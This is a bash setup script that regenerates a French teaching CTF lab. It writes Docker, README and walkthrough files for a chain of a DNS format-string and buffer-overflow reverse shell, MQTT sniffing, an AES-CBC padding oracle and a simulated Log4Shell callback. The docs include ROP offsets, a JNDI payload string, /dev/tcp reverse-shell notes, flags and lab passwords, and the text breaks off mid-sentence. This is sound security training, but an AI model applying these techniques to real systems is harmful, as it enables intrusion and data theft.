#!/usr/bin/env bash
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT"

# Build the complete source tree (generated without caches or local .env).

mkdir -p "$ROOT/$(dirname ".env.example")"
cat > "$ROOT/.env.example" <<'EOF'
# Copier en .env puis adapter.
# Format flags : ENSEIRB{...}

# --- Flags de scoring (un par épreuve) ---
FLAG_EPREUVE1=ENSEIRB{dns_pwn_sh3ll_0bt41n3d}
FLAG_EPREUVE2=ENSEIRB{mqtt_pr0v1s10n1ng_l34k}
FLAG_EPREUVE3=ENSEIRB{cbc_p4dd1ng_0r4cl3_m4st3r}
FLAG_EPREUVE4=ENSEIRB{l0g4sh3ll_00b_b00m3r4ng}

# --- Artefact de pivot (pas un flag) ---
# Mot de passe du compte MQTT `analyste` — lu via shell sur dns-server
MQTT_PASSWORD=ENSEIRB{mqtt_br0k3r_p4ss_2026}
# Générer avant le déploiement : openssl rand -hex 32
JWT_HS256_KEY=

# --- Comptes ---
BASTION_USER=analyste
BASTION_PASSWORD=ENSEIRB2026

DNS_USER=analyste
DNS_PASSWORD=ENSEIRB2026

# --- Ports exposés ---
PORT_BASTION_SSH=18122
PORT_WEB_HTTP=18180
PORT_DNS_UDP=15453

EOF
chmod 644 "$ROOT/.env.example"

mkdir -p "$ROOT/$(dirname ".gitignore")"
cat > "$ROOT/.gitignore" <<'EOF'
.env
*.log
**/solution/__pycache__/
**/files/__pycache__/
**/build/
**/*.o
**/vuln_dns_server

EOF
truncate -s 94 "$ROOT/.gitignore"
chmod 644 "$ROOT/.gitignore"

mkdir -p "$ROOT/$(dirname "README.md")"
cat > "$ROOT/README.md" <<'EOF'
# BatiRenov CTF — "ret2win-avance"

Chaîne de 4 épreuves progressives autour d'une infrastructure de bâtiment
connecté : **pwn → MitM/crypto → web/Log4Shell**.

## Architecture (résumé)

```
[Joueur] --SSH--> [bastion:172.32.0.10]  (dmz_net)
                     |
                     v
        (dmz_net) [dns-server:172.32.0.20]  <-- dual-homed (pivot)
                     |
                     v
        (telecom_net) [mqtt-broker:172.33.0.30] [crypto-oracle:172.33.0.40]
                     ^
                     |  (le JWT admin obtenu sert sur la web)
        (dmz_net) [web-admin:172.32.0.30] --Log4Shell OOB--> [dns-server]
```

Voir `docs/ARCHITECTURE.md` pour le détail.

## Chaîne des flags

| # | Flag | Où | Débloque |
|---|------|-----|----------|
| 1 | `FLAG_EPREUVE1` | `/flag.txt` sur `dns-server` | Accès shell → pivot vers `telecom_net` |
| 2 | `FLAG_EPREUVE2` | Champ `flag` du topic MQTT `telecom/provisioning` | Ciphertext pour l'épreuve 3 |
| 3 | `FLAG_EPREUVE3` | Réponse oracle après déchiffrement | JWT `role:admin` |
| 4 | `FLAG_EPREUVE4` | Callback DNS OOB | Fin de chaîne |

Voir `docs/FLAGS.md`.

## Démarrage rapide

```bash
cp .env.example .env
# Set JWT_HS256_KEY to a random secret distinct from MQTT_PASSWORD.
docker compose up -d --build
```

Accès joueur :
- **SSH bastion** : `ssh -p 18122 analyste@localhost` (mot de passe : voir `.env`)
- **Web admin** : http://localhost:18180
- **DNS direct** (optionnel) : UDP 15453 → `dns-server:53`

## Structure

- `epreuve1_pwn/`     — DNS server vulnérable (format string + BoF → ret2system)
- `epreuve2_mitm/`    — Broker Mosquitto + provisioner du ciphertext
- `epreuve3_crypto/`  — Oracle de padding AES-CBC (Flask)
- `epreuve4_web_rce/` — Panneau admin Flask + chat façade + Log4j 2.14.1 vulnérable
- `bastion/`          — Machine d'entrée joueur (SSH, propre, sans flags)

## Déploiement plateforme

Le joueur reçoit **soit** un compte SSH sur le bastion **soit** l'IP:port du
web admin **soit les deux**. Le pivot vers `telecom_net` se fait exclusivement
via le shell obtenu sur `dns-server` (épreuve 1).

EOF
chmod 644 "$ROOT/README.md"

mkdir -p "$ROOT/$(dirname "docker-compose.yml")"
cat > "$ROOT/docker-compose.yml" <<'EOF'
# =============================================================================
# BatiRenov CTF — compose global (4 cibles + bastion optionnel)
# =============================================================================
services:

  # ---------------- Bastion (entrée joueur, profile "player-access") --------
  bastion:
    build:
      context: ./bastion
      dockerfile: Dockerfile.bastion
    container_name: ctf_batirenov_bastion
    hostname: bastion
    environment:
      BASTION_USER: ${BASTION_USER:-analyste}
      BASTION_PASSWORD: ${BASTION_PASSWORD:-ENSEIRB2026}
    ports:
      - "${PORT_BASTION_SSH:-18122}:22"
    networks:
      dmz_net:
        ipv4_address: 172.32.0.10
    profiles: ["player-access"]

  # ---------------- Épreuve 1 : DNS server vuln (dual-homed pivot) ---------
  dns-server:
    build:
      context: ./epreuve1_pwn
      dockerfile: Dockerfile.cible
    container_name: ctf_batirenov_dns
    cap_add:
      - SYS_PTRACE
    hostname: dns-server
    environment:
      FLAG_EPREUVE1: ${FLAG_EPREUVE1}
      MQTT_PASSWORD: ${MQTT_PASSWORD}
      DNS_USER: ${DNS_USER:-analyste}
    ports:
      - "${PORT_DNS_UDP:-15453}:53/udp"
    networks:
      dmz_net:
        ipv4_address: 172.32.0.20
      telecom_net:
        ipv4_address: 172.33.0.20
    depends_on: [mqtt-broker, crypto-oracle]

  # ---------------- Épreuve 2 : broker MQTT + provisioner ------------------
  mqtt-broker:
    build:
      context: ./epreuve2_mitm
      dockerfile: Dockerfile.broker
    container_name: ctf_batirenov_mqtt
    hostname: mqtt-broker
    environment:
      MQTT_PASSWORD: ${MQTT_PASSWORD}
      FLAG_EPREUVE2: ${FLAG_EPREUVE2}
    networks:
      telecom_net:
        ipv4_address: 172.33.0.30
    depends_on: [crypto-oracle]
    volumes:
      - oracle_secret:/oracle-secret:ro

  # ---------------- Épreuve 3 : oracle de padding AES-CBC -----------------
  crypto-oracle:
    build:
      context: ./epreuve3_crypto
      dockerfile: Dockerfile.oracle
    container_name: ctf_batirenov_oracle
    hostname: crypto-oracle
    environment:
      FLAG_EPREUVE3: ${FLAG_EPREUVE3}
      JWT_HS256_KEY: ${JWT_HS256_KEY:?Set JWT_HS256_KEY in .env}
    networks:
      telecom_net:
        ipv4_address: 172.33.0.40
    volumes:
      - oracle_secret:/app/secret

  # ---------------- Épreuve 4 : panneau admin Flask + Log4Shell -----------
  web-admin:
    build:
      context: ./epreuve4_web_rce
      dockerfile: Dockerfile.web
    container_name: ctf_batirenov_web
    hostname: web-admin
    environment:
      FLAG_EPREUVE4: ${FLAG_EPREUVE4}
      JWT_HS256_KEY: ${JWT_HS256_KEY:?Set JWT_HS256_KEY in .env}
      # Hôte vers lequel le Log4Shell doit faire le callback OOB
      OOB_HOST: ${OOB_HOST:-dns-server}
    ports:
      - "${PORT_WEB_HTTP:-18180}:80"
    networks:
      dmz_net:
        ipv4_address: 172.32.0.30

networks:
  dmz_net:
    driver: bridge
    ipam:
      config:
        - subnet: 172.32.0.0/24
  telecom_net:
    driver: bridge
    ipam:
      config:
        - subnet: 172.33.0.0/24

volumes:
  oracle_secret:

EOF
chmod 644 "$ROOT/docker-compose.yml"

mkdir -p "$ROOT/$(dirname "bastion/Dockerfile.bastion")"
cat > "$ROOT/bastion/Dockerfile.bastion" <<'EOF'
FROM ubuntu:22.04
ENV DEBIAN_FRONTEND=noninteractive
RUN apt-get update && apt-get install -y --no-install-recommends \
      openssh-server \
      nmap \
      netcat-openbsd \
      tcpdump \
      curl \
      python3 \
      python3-pip \
      gdb \
      binutils \
      vim \
    && rm -rf /var/lib/apt/lists/*

RUN mkdir /var/run/sshd && ssh-keygen -A
RUN useradd -m -s /bin/bash analyste && echo "analyste:ENSEIRB2026" | chpasswd
RUN echo "AllowUsers analyste" >> /etc/ssh/sshd_config

COPY files/motd.txt /etc/motd

EXPOSE 22
CMD ["/usr/sbin/sshd", "-D"]

EOF
truncate -s 567 "$ROOT/bastion/Dockerfile.bastion"
chmod 644 "$ROOT/bastion/Dockerfile.bastion"

mkdir -p "$ROOT/$(dirname "bastion/README.md")"
cat > "$ROOT/bastion/README.md" <<'EOF'
# Bastion (entrée joueur, optionnel)

Machine propre sur `dmz_net` (172.32.0.10). Pas de flag, pas de solution.
Le joueur s'y connecte en SSH (`PORT_BASTION_SSH`, user/mdp dans `.env`)
et attaque `dns-server` depuis là.

Inclus uniquement si le déploiement le souhaite :
    docker compose --profile player-access up -d

EOF
truncate -s 323 "$ROOT/bastion/README.md"
chmod 644 "$ROOT/bastion/README.md"

mkdir -p "$ROOT/$(dirname "bastion/files/motd.txt")"
cat > "$ROOT/bastion/files/motd.txt" <<'EOF'
==============================================================
  Bastion BatiRenov — Point d'entrée pentest
==============================================================
Vous êtes sur le bastion. Le réseau "telecom_net" n'est PAS
joignable directement depuis cette machine.

Cibles visibles depuis ce bastion (dmz_net) :
  - 172.32.0.20:53/udp   dns-server   (à exploiter en premier)
  - 172.32.0.30:80/tcp   web-admin    (utilisable plus tard)

Le binaire vuln_dns_server est dans /opt/ (analyse locale).
Bonne chasse.
==============================================================

EOF
truncate -s 590 "$ROOT/bastion/files/motd.txt"
chmod 644 "$ROOT/bastion/files/motd.txt"

mkdir -p "$ROOT/$(dirname "docs/ARCHITECTURE.md")"
cat > "$ROOT/docs/ARCHITECTURE.md" <<'EOF'
# Architecture détaillée

## Réseaux Docker

| Réseau | Subnet | Rôle |
|---|---|---|
| `dmz_net` | 172.32.0.0/24 | Exposé joueur (bastion, dns, web) |
| `telecom_net` | 172.33.0.0/24 | Interne (dns pivot, mqtt, oracle) |

## Conteneurs

| Conteneur | Réseaux | IP(s) | Rôle |
|---|---|---|---|
| `bastion` | dmz | 172.32.0.10 | Entrée joueur (SSH 18122→22) |
| `dns-server` | dmz + telecom | 172.32.0.20 / 172.33.0.20 | Cible pwn — **pivot** dual-homed |
| `web-admin` | dmz | 172.32.0.30 | Panneau admin Flask + Log4j (18180→80) |
| `mqtt-broker` | telecom | 172.33.0.30 | Mosquitto + provisioner |
| `crypto-oracle` | telecom | 172.33.0.40 | Oracle padding (Flask, port 5000) |

## Flux de progression

1. `joueur → bastion` (SSH) : point d'entrée propre.
2. `bastion → dns-server:53/udp` : exploit fmt string + BoF → reverse shell.
3. `dns-shell → mqtt-broker:1883` : souscription, sniff du topic
   `telecom/provisioning` → flag 2 + ciphertext (pas de clé HS256).
4. `dns-shell → crypto-oracle:5000` : POST `/decrypt` en boucle → padding
   oracle → déchiffrement du JWT `role:admin`.
5. `joueur (bastion) → web-admin:18180` : login JWT, accès `/admin/chatbot`,
   payload JNDI détecté par le service Java → datagramme UDP vers `dns-server`,
   preuve OOB, flag 4.

## Pourquoi le pivot est *réel*

- `telecom_net` n'est **pas** routé depuis `dmz_net` (pas de port publish).
- Seul `dns-server` est dual-homed → seule voie d'accès aux services telecom.
- `crypto-oracle` génère le JWT chiffré une fois ; le provisioner lit ce
  ciphertext dans un volume Docker partagé en lecture seule, non monté dans
  le pivot joueur. La clé HS256 n'est pas exposée sur MQTT et est distincte
  du mot de passe MQTT.
- Une fois le shell DNS obtenu, le joueur peut : `pip install paho-mqtt`,
  `curl http://crypto-oracle:5000/decrypt`, etc.
- Le ret2system (et non ret2win) est nécessaire pour avoir un shell interactif
  capable de faire ce pivot via l’exploit ret2system fourni.

## OOB Log4Shell

- `web-admin` peut joindre `dns-server` (même `dmz_net`).
- Le `LogProcessor` Java détecte un schéma JNDI dans le message, sanitise
  `FLAG_EPREUVE4` en label DNS de 63 caractères maximum, puis envoie un
  datagramme UDP brut contenant `<label>.dns-server` sur le port 53.
- Cette épreuve est une simulation pédagogique OOB : elle ne lance pas de
  serveur LDAP et ne charge pas de classe distante.
- Un joueur peut observer le datagramme avec `tcpdump -ni any udp port 53`
  sur `dns-server` ou capturer les octets avec un listener UDP.

EOF
chmod 644 "$ROOT/docs/ARCHITECTURE.md"

mkdir -p "$ROOT/$(dirname "docs/CHECKLIST.md")"
cat > "$ROOT/docs/CHECKLIST.md" <<'EOF'
# Checklist d'implémentation

## Épreuve 1 — pwn
- [x] Refactor `vuln_dns_server.c` : supprimer `get_flag`, garder `system@plt`
- [x] Vérifier les offsets canary / PIE / pop rdi sur le binaire Docker après build
- [x] Obtenir une session reverse shell interactive via `solution/exploit.py`
- [x] Placer `/flag.txt` + `/home/analyste/.mqtt_pass`

## Épreuve 2 — mitm
- [x] Mosquitto avec auth `analyste:<MQTT_PASSWORD>` + `allow_anonymous false`
- [x] Provisioner publie le ciphertext issu de l'oracle + le flag 2, sans clé HS256
- [x] Topic unique : `telecom/provisioning`
- [x] Vérifier sniff depuis `dns-shell` (paho-mqtt ou mosquitto_sub)

## Épreuve 3 — crypto
- [x] Oracle Flask : `/decrypt` (POST b64) → 200 si padding OK, 400 sinon
- [x] `secret.bin` = ciphertext AES-CBC créé une fois par crypto-oracle
- [x] Vérifier `solution/padbuster.py` récupère le JWT complet

## Épreuve 4 — web_rce
- [x] Flask `/login` (vérif JWT HS256 avec la clé partagée avec crypto-oracle)
- [x] `/admin/chatbot` (POST message) → log via Java Log4j 2.14.1
- [x] `LogProcessor` utilise Log4j vuln (JNDI lookup activé)
- [x] Callback UDP simulé vers dns-server (label = FLAG_EPREUVE4)
- [x] `solution/log4shell.py` envoie le payload JNDI simulé

## Infra
- [x] `docker compose up -d --build`
- [x] `telecom_net` injoignable depuis `bastion`
- [x] `dns-server` dual-homed OK
- [x] Ports exposés : 18122 (bastion), 18180 (web), 15453 (dns)

EOF
chmod 644 "$ROOT/docs/CHECKLIST.md"

mkdir -p "$ROOT/$(dirname "docs/DOCUMENTATION_COMPLETE.md")"
cat > "$ROOT/docs/DOCUMENTATION_COMPLETE.md" <<'EOF'
# BatiRenov CTF — Documentation complète

## 1. Présentation générale

BatiRenov CTF est une chaîne de quatre épreuves dans laquelle le joueur
compromet progressivement une infrastructure fictive de bâtiment connecté.
Chaque épreuve fournit l'artefact nécessaire à l'épreuve suivante :

1. Exploitation mémoire du serveur DNS pour obtenir un shell distant.
2. Utilisation du shell pour rejoindre le réseau interne MQTT et récupérer
   le flag 2 ainsi qu'un ciphertext (sans clé HS256).
3. Déchiffrement du ciphertext avec une attaque de padding oracle et obtention
   d'un JWT administrateur.
4. Utilisation du JWT pour atteindre le chatbot administrateur et déclencher
   un callback DNS hors bande contenant le quatrième flag.

Le scénario est conçu pour enseigner une progression réaliste :

- exploitation de système ;
- pivot réseau ;
- interceptions ou échanges MQTT ;
- cryptographie applicative ;
- JWT ;
- HTTP administrateur ;
- Log4Shell/OOB ;
- exploitation et exfiltration de preuves.

## 2. Objectif pédagogique

Le challenge met en relation plusieurs compétences rarement proposées ensemble
dans une seule chaîne :

- lecture et exploitation d'un format string ;
- compréhension d'un buffer overflow ;
- contournement pratique d'un stack canary ;
- exploitation PIE ;
- utilisation d'un gadget ROP ;
- appel à `system@plt` ;
- reverse shell ;
- pivot vers un réseau Docker non publié ;
- authentification MQTT ;
- analyse d'un topic retenu ;
- AES-CBC ;
- PKCS#7 ;
- padding oracle ;
- JWT HS256 ;
- contrôle d'accès HTTP ;
- vulnérabilité Java Log4j/JNDI ;
- preuve hors bande par callback DNS.

## 3. Architecture globale

### 3.1 Réseaux Docker

Deux réseaux bridged sont utilisés :

| Réseau | Sous-réseau | Usage |
|---|---|---|
| `dmz_net` | `172.32.0.0/24` | Zone exposée au joueur |
| `telecom_net` | `172.33.0.0/24` | Services internes MQTT et crypto |

Les adresses fixes sont :

| Conteneur | Réseau | Adresse |
|---|---|---|
| `bastion` | `dmz_net` | `172.32.0.10` |
| `dns-server` | `dmz_net` | `172.32.0.20` |
| `dns-server` | `telecom_net` | `172.33.0.20` |
| `web-admin` | `dmz_net` | `172.32.0.30` |
| `mqtt-broker` | `telecom_net` | `172.33.0.30` |
| `crypto-oracle` | `telecom_net` | `172.33.0.40` |

La séparation réseau est importante : `telecom_net` n'est pas publié sur l'hôte
et le bastion ne peut pas y accéder directement. Le seul pivot prévu est le
serveur DNS dual-homed. Son second interface lui donne accès à
`telecom_net`.

### 3.2 Services Docker

#### Bastion

Le bastion est une machine Ubuntu 22.04 optionnelle démarrée avec le profil
Docker `player-access`.

Elle contient notamment :

- OpenSSH ;
- Python ;
- GDB ;
- Binutils ;
- Nmap ;
- Netcat ;
- Tcpdump ;
- Curl.

Il constitue l'un des points d'entrée possibles pour le joueur. Il n'a aucun
flag. Son port SSH est publié sur `18122`.

#### DNS vulnérable

Le conteneur `dns-server` contient :

- Ubuntu 22.04 ;
- GCC ;
- le binaire PIE `vuln_dns_server` ;
- Python ;
- Mosquitto clients ;
- Netcat ;
- Tcpdump ;
- GDB ;
- le mot de passe MQTT ;
- le flag de l'épreuve 1.

Le service écoute sur UDP/53. Il est situé sur les deux réseaux Docker.

#### Broker MQTT

Le conteneur `mqtt-broker` utilise Eclipse Mosquitto 2.0. Il impose :

- `allow_anonymous false` ;
- un fichier de mots de passe ;
- l'utilisateur `analyste`.

Un provisioner Python se connecte à Mosquitto et publie périodiquement :

- le flag de l'épreuve 2 ;
- le ciphertext AES-CBC produit une seule fois par `crypto-oracle` ;
- un identifiant d'équipement ;
- des indications techniques ;
- du bruit sur les autres topics.

La clé HS256 n'est pas publiée et est distincte du mot de passe MQTT.
`crypto-oracle` écrit le ciphertext dans un volume Docker que le provisioner
monte en lecture seule ; ce volume n'est pas monté dans le pivot joueur.

Le topic principal est `telecom/provisioning`.

#### Oracle crypto

Le conteneur `crypto-oracle` est une application Flask accessible sur
`telecom_net:5000`.

Il expose :

- `GET /` : documentation minimale ;
- `POST /decrypt` : réponse selon la validité du padding PKCS#7.

L'endpoint accepte un base64 représentant `IV || ciphertext`.

#### Web admin

Le conteneur `web-admin` combine :

- une façade Flask ;
- une interface de chatbot ;
- un service Java sur `localhost:9000` ;
- Log4j 2.14.1 ;
- un mécanisme pédagogique de callback OOB.

Le port HTTP est publié sur `18180`.

## 4. Déroulé attendu de la partie

### 4.1 Entrée dans le jeu

Le joueur reçoit au minimum l'une des informations suivantes :

- les identifiants du bastion ;
- l'adresse du web admin ;
- les ports publiés.

Une méthode normale consiste à se connecter au bastion :

```bash
ssh -p 18122 analyste@localhost
```

Sur le bastion, le joueur découvre :

- le DNS vulnérable sur `172.32.0.20:53/udp` ;
- le web admin sur `172.32.0.30:80/tcp` ;
- les outils nécessaires à l'analyse réseau et à l'exploit.

### 4.2 Épreuve 1 — DNS pwn

#### Vulnérabilité format string

Le serveur construit sa réponse avec :

```c
sprintf(out_buf + out_len, response);
```

Cette utilisation permet au joueur d'envoyer des spécificateurs comme
`%1$p`, `%2$p` ou `%3$p`.

Le binaire fournit volontairement trois informations utiles :

- `%1$p` : adresse de la fonction `process_dns_packet` dans l'espace PIE ;
- `%2$p` : stack canary ;
- `%3$p` : adresse du buffer reçu dans la pile.

Cette simplification permet au joueur d'étudier le principe d'un format
string, d'un canary, d'un PIE leak et d'une adresse de buffer sans dépendre
de valeurs non reproductibles.

Les offsets intégrés dans l'exploit de référence sont :

| Élément | Offset |
|---|---|
| `process_dns_packet` | `0x12d5` |
| `pop rdi; ret` | `0x12bc` |
| `system@plt` | `0x1130` |
| Gadget `ret` | `0x101a` |

#### Vulnérabilité buffer overflow

Après la réponse format string, le serveur exécute :

```c
memcpy(buffer, response, len);
```

La variable `buffer` contient 64 octets tandis que la réponse peut venir
d'un datagramme UDP plus grand. Cette absence de borne permet
l'écrasement du frame après les positions prévues :

1. zones de remplissage ;
2. canary ;
3. saved RBP ;
4. chaîne ROP ;
5. adresse de commande ;
6. commande shell.

Le script `finder.py` recherche les trois positions utiles. Le script
`exploit.py` :

1. vide les anciennes réponses UDP ;
2. récupère l'adresse PIE ;
3. récupère le canary ;
4. récupère l'adresse du buffer ;
5. calcule la base PIE ;
6. construit la chaîne ROP ;
7. place une commande reverse shell après la chaîne ;
8. envoie le payload UDP.

L'appel inverse prévu utilise `/dev/tcp` ou Bash.

#### Résultat attendu

Le joueur obtient un shell root sur `dns-server` et vérifie :

```bash
cat /flag.txt
```

Il découvre également :

```bash
cat /home/analyste/.mqtt_pass
```

Le premier flag est :

```text
ENSEIRB{dns_pwn_sh3ll_0bt41n3d}
```

Le mot de passe MQTT est un artefact de pivot, pas le deuxième flag.

### 4.3 Épreuve 2 — MQTT et fuite de provisioning

Une fois sur `dns-server`, le joueur accède au sous-réseau interne avec
Mosquitto.

La commande naturelle est :

```bash
mosquitto_sub \
  -h mqtt-broker \
  -u analyste \
  -P "$(cat /home/analyste/.mqtt_pass)" \
  -t 'telecom/provisioning' \
  -v
```

Le payload contient :

- `device` ;
- `ciphertext` ;
- `nonce_hint` ;
- `flag` (valeur de `FLAG_EPREUVE2`).

Le provisioner publie aussi des faux topics. Le ciphertext est le produit
d'un vrai JWT HS256 administrateur chiffré en AES-CBC.

Le joueur conserve :

- `ciphertext`.

La clé HS256 est distincte du mot de passe MQTT et n'est jamais publiée. Le
JWT chiffré est créé une seule fois par `crypto-oracle`, qui l'écrit dans un
volume monté en lecture seule par le provisioner. Le deuxième flag est fourni
directement dans le payload MQTT.

Pour ce challenge, le flag est :

```text
ENSEIRB{mqtt_pr0v1s10n1ng_l34k}
```

### 4.4 Épreuve 3 — Padding oracle AES-CBC

Le joueur accède ensuite à :

```text
http://crypto-oracle:5000
```

Le `ciphertext` reçu contient :

```text
IV (16 octets) || ciphertext AES-CBC
```

L'attaque attendue est :

1. Découper le flux en blocs de 16 octets.
2. Envoyer une version fabriquée à `/decrypt`.
3. Modifier un octet de chaque bloc.
4. Déduire la validité du PKCS#7.
5. Reconstruire le bloc intermédiaire.
6. XORer avec le bloc précédent.
7. Répéter pour chaque bloc.
8. Retirer le dernier padding.

Pour un bloc cible `C_i`, l'algorithme teste les valeurs modifiées du
bloc précédent fabriqué jusqu'à obtenir HTTP 200. Après avoir trouvé
le byte intermédiaire, il calcule :

```text
plaintext_i = intermediate_i XOR previous_i
```

Le script `padbuster.py` contient cette attaque. Il doit être exécuté avec
la chaîne base64 extraite du MQTT.

Le plaintext doit être un JWT signé HS256 contenant :

```json
{
  "role": "admin",
  "sub": "access-controller-01"
}
```

Le JWT est signé avec la clé partagée par `crypto-oracle` et `web-admin`,
distincte du mot de passe MQTT et jamais envoyée au provisioner.

Après déchiffrement valide, l'oracle renvoie :

- le plaintext base64 ;
- le troisième flag.

Le troisième flag est :

```text
ENSEIRB{cbc_p4dd1ng_0r4cl3_m4st3r}
```

### 4.5 Épreuve 4 — JWT admin et callback OOB

Le joueur utilise le JWT déchiffré et signé pour accéder au web admin depuis
le bastion ou directement depuis son poste si le port est publié.

#### Login

`POST /login` ne délivre volontairement qu'un JWT avec :

```json
{
  "role": "user"
}
```

La route d'authentification ne constitue donc pas une issue pour devenir
administrateur. L'accès admin ne peut être obtenu qu'avec le JWT récupéré
via la chaîne MQTT/CBC.

Les endpoints protégés vérifient :

- présence d'un header `Authorization: Bearer <jwt>` ;
- signature HS256 ;
- clé secrète ;
- claim `role=admin`.

#### Chatbot

Le JWT admin permet :

- `GET /admin/dashboard` ;
- `GET /admin/chatbot` ;
- `POST /admin/chatbot`.

Le chatbot transmet le champ `message` à un service Java local sur
`127.0.0.1:9000/log`.

#### Log4Shell

Le service Java est compilé avec :

- Java 17 ;
- Log4j API/Core 2.14.1 ;
- Maven Shade.

Le payload attendu contient une chaîne JNDI, par exemple :

```text
${jndi:dns://probe/dns-server}
```

Dans un modèle réel, cette chaîne pourrait déclencher une recherche JNDI
LDAP/DNS. Dans ce challenge, le service Java :

1. détecte le schéma JNDI ;
2. résout le nom d'hôte OOB ;
3. construit un label contenant le flag ;
4. envoie un datagramme UDP sur le port 53 du DNS.

Le label OOB est construit comme une chaîne DNS lisible :

```text
enseirbl0g4sh3ll-00b-b00m3r4ng.dns-server
```

Le payload peut être envoyé via le script de référence :

```bash
python3 log4shell.py \
  http://localhost:18180 \
  '<JWT_ADMIN>' \
  172.32.0.20
```

Un listener ou `tcpdump` sur `dns-server` permet d'observer le callback.

Le quatrième flag est :

```text
ENSEIRB{l0g4sh3ll_00b_b00m3r4ng}
```

## 5. Pipeline complète attendue

La résolution en chaîne peut être représentée ainsi :

```text
[Bastion]
  |
  | SSH / accès DMZ
  v
[DNS vulnérable]
  |
  | format string + buffer overflow
  v
[Reverse shell root]
  |
  | lecture /flag.txt
  | lecture /home/analyste/.mqtt_pass
  v
[MQTT broker 172.33.0.30:1883]
  |
  | topic telecom/provisioning
  v
[Flag 2 + ciphertext AES-CBC]
  |
  | padding oracle
  v
[Crypto oracle 172.33.0.40:5000]
  |
  | JWT admin déchiffré
  v
[Web admin 172.32.0.30:80]
  |
  | JWT admin dans Authorization
  v
[Chatbot administrateur]
  |
  | JNDI détecté
  v
[Callback UDP vers DNS]
  |
  v
[Flag 4]
```

La chaîne peut être résumée avec quatre artefacts principaux :

| Étape | Entrée | Action | Sortie |
|---|---|---|---|
| 1 | Datagramme UDP vers DNS | Format string + BoF | Shell root |
| 2 | Mot de passe MQTT | Souscription MQTT | Flag 2 + ciphertext |
| 3 | Ciphertext AES-CBC | Padding oracle | JWT admin + flag |
| 4 | JWT admin | Chatbot Log4j | Callback + flag |

## 6. Outils mis en oeuvre

### 6.1 Infrastructure

- Docker ;
- Docker Compose ;
- Linux bridged networks ;
- profils Compose ;
- variables d'environnement ;
- scripts d'entrée de conteneur ;
- ports hôte optionnels.

### 6.2 Épreuve 1

- GCC ;
- Ubuntu 22.04 ;
- ELF PIE ;
- Stack protector ;
- GDB ;
- ObjDump ;
- Netcat ;
- Python ;
- UDP sockets ;
- format string ;
- ROP ;
- `/dev/tcp`.

### 6.3 Épreuve 2

- Eclipse Mosquitto ;
- Mosquitto clients ;
- MQTT 3.1.1 ;
- Paho MQTT ;
- Python ;
- PyJWT ;
- Cryptography ;
- AES-CBC ;
- retenue MQTT.

### 6.4 Épreuve 3

- Flask ;
- Python 3.12 ;
- Cryptography ;
- PyJWT ;
- HTTP JSON ;
- AES-CBC ;
- PKCS#7 ;
- padding oracle ;
- script Python de reconstruction.

### 6.5 Épreuve 4

- Flask ;
- PyJWT ;
- Requests ;
- Java 17 ;
- Maven ;
- Log4j 2.14.1 ;
- HttpServer Java ;
- UDP socket ;
- Tcpdump ;
- DNS/UDP OOB.

## 7. Fichiers importants

| Fichier | Rôle |
|---|---|
| `docker-compose.yml` | Déploiement global |
| `.env.example` | Flags, clés, comptes et ports |
| `epreuve1_pwn/files/vuln_dns_server.c` | Binaire DNS vulnérable |
| `epreuve1_pwn/solution/finder.py` | Recherche des leaks |
| `epreuve1_pwn/solution/exploit.py` | Exploit ret2system |
| `epreuve2_mitm/files/provisioner.py` | Génération du JWT/Ciphertext |
| `epreuve2_mitm/files/mosquitto.conf` | Authentification MQTT |
| `epreuve3_crypto/files/oracle.py` | Oracle padding |
| `epreuve3_crypto/solution/padbuster.py` | Attaque CBC |
| `epreuve4_web_rce/files/app.py` | Flask admin |
| `epreuve4_web_rce/files/log4j/LogProcessor.java` | Service Java/Callback |
| `epreuve4_web_rce/solution/log4shell.py` | Injection de référence |
| `init.sh` | Reconstruction complète du projet |

## 8. Déploiement

### 8.1 Préparation

```bash
cd ret2win-avance
cp .env.example .env
```

Les variables doivent être vérifiées avant démarrage.

### 8.2 Build

```bash
docker compose build
```

### 8.3 Démarrage complet

```bash
docker compose --profile player-access up -d
```

### 8.4 Arrêt

```bash
docker compose down -v --remove-orphans
```

### 8.5 Reconstruction depuis `init.sh`

Dans un dossier vide :

```bash
cp init.sh /chemin/dossier-vide/
cd /chemin/dossier-vide
chmod +x init.sh
./init.sh
```

Le script ne recrée ni le `.env` ni les caches Python.

## 9. Ports accessibles

| Service | Port hôte | Port conteneur |
|---|---|---|
| Bastion SSH | `18122` | `22` |
| Web admin | `18180` | `80` |
| DNS UDP | `15453` | `53/udp` |

Les ports du broker MQTT, du service crypto et du service Java ne sont pas
publiés sur l'hôte. Ils ne sont accessibles que depuis les réseaux Docker
prévus.

## 10. Flags

| Épreuve | Flag |
|---|---|
| 1 | `ENSEIRB{dns_pwn_sh3ll_0bt41n3d}` |
| 2 | `ENSEIRB{mqtt_pr0v1s10n1ng_l34k}` |
| 3 | `ENSEIRB{cbc_p4dd1ng_0r4cl3_m4st3r}` |
| 4 | `ENSEIRB{l0g4sh3ll_00b_b00m3r4ng}` |

Le mot de passe MQTT n'est pas un flag de scoring :

```text
ENSEIRB{mqtt_br0k3r_p4ss_2026}
```

## 11. Validation effectuée

Cette section décrit les contrôles à exécuter avant soutenance. Les éléments
ci-dessous ne doivent être cochés comme validés qu'après conservation d'une
sortie de commande ou d'une capture correspondante :

- [x] build Docker propre et sans cache ;
- [x] syntaxe Bash/Python/Compose validée ;
- [x] offsets PIE, gadget `pop rdi; ret`, `system@plt` et gadget `ret`
  vérifiés sur le `vuln_dns_server` effectivement construit ;
- [x] les trois leaks `LEAK1`, `LEAK2`, `LEAK3` fonctionnels ;
- [x] reverse shell ret2system interactif obtenu ;
- [x] `/flag.txt` et `.mqtt_pass` accessibles et cohérents avec l'environnement ;
- [x] MQTT authentifié et ciphertext publié ;
- [x] flag 2 et ciphertext MQTT récupérés, sans exposition de la clé HS256 ;
- [x] oracle padding répondant avec HTTP 200/400 ;
- [x] JWT admin récupéré par l'attaque de padding oracle ;
- [x] `/login` ne donnant que le rôle `user` ;
- [x] `/admin/dashboard` acceptant le JWT admin et refusant le JWT user ;
- [x] chatbot admin répondant ;
- [x] datagramme UDP simulé déclenché avec le label flag ;
- [x] preuve locale `/tmp/oob.log` contenant
  `enseirbl0g4sh3ll-00b-b00m3r4ng.dns-server`.

Commande de reprise recommandée :

```bash
docker compose down -v --remove-orphans
docker compose build --no-cache
docker compose --profile player-access up -d
docker compose ps
```

## 12. Limites de sécurité pédagogique

Le challenge utilise volontairement des simplifications.

### 12.1 Log4Shell

Le service Java contient Log4j 2.14.1, mais le callback n'est pas une
